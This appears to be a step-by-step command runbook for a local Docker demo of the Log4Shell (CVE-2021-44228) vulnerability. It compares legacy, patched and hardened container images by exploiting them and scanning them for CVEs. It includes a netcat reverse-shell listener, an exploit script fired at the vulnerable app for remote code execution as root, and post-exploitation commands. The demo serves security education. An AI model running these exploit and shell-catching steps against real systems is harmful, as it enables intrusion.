# Commands — step by step

Every command for the full demo, in presentation order. Mirrors the README.
Run from the repo root. Two terminals: **A** (shell catcher) and **B** (everything else).

Prereqs once: Docker Desktop (with `docker compose`) and a scanner —
`brew install grype` (or trivy). First build needs Internet; after that, offline.

Ports: legacy `:8080` · hardened `:8081` · upstream `:8082` · CG-base+old-log4j `:8083`.

---

## 0. Build & start all containers — Terminal B
```bash
docker compose up -d --build
docker compose ps        # confirm vulnerable/upstream/cgbase/hardened + attacker are Up
```
Open <http://localhost:8080> to show the plain login page.

Only need the headline before/after? Start a subset:
```bash
docker compose up -d --build vulnerable-app hardened-app attacker
```

## 1. Start the shell catcher — Terminal A
```bash
docker compose exec attacker nc -lvnp 4444
```
(Leave it blocking.)

## 2. Fire the exploit at the LEGACY app — Terminal B
```bash
./scripts/exploit.sh
```

## 3a. Interactive shell lands — Terminal A
```sh
id ; hostname ; cat /etc/os-release ; exit
```

## 3b. Backup proof of RCE (always works) — Terminal B
```bash
docker compose exec vulnerable-app cat /tmp/pwned
# PWNED via Log4Shell (CVE-2021-44228) on <host> as uid=0(root) ...
```

## 4. Scan all four images — Terminal B
```bash
./scripts/scan.sh
```
Read the summary as a story: variant 1→2 closes the RCE (patched library),
variant 3 (CG base + old log4j) **still** shows Log4Shell, variant 4 is clean.

## 5. Make the "base ≠ dependency" point live — Terminal B
```bash
./scripts/exploit.sh http://localhost:8083    # CG base + old log4j
docker compose logs attacker | tail            # LDAP callout IS logged
docker compose exec cgbase-app ls /tmp/pwned    # expect: no such file (no shell)
```

## 6. Confirm Chainguard-done-right is clean — Terminal B
```bash
./scripts/exploit.sh http://localhost:8081    # CG full (hardened)
docker compose logs attacker | tail            # no new callout (patched log4j)
docker compose exec hardened-app ls /tmp/pwned  # no such file
```

## 7. (Optional) current upstream baseline — Terminal B
```bash
./scripts/exploit.sh http://localhost:8082    # temurin:8-jre + 2.17.1 -> also safe
```

## 8. Tear down — Terminal B
```bash
docker compose down
```

---

## One-paste cheat sheet (non-interactive proof only)
```bash
docker compose up -d --build
./scripts/exploit.sh                                       # legacy -> RCE
docker compose exec vulnerable-app cat /tmp/pwned          # RCE proof
./scripts/scan.sh                                          # 4-way CVE comparison
./scripts/exploit.sh http://localhost:8083                 # CG base + old log4j
docker compose exec cgbase-app ls /tmp/pwned || echo "cgbase: no shell"
docker compose logs attacker | tail                        # callout still fired for :8083
docker compose exec hardened-app ls /tmp/pwned || echo "hardened: not exploited"
docker compose down
```

## Reset between runs
```bash
docker compose down && docker compose up -d --build
```
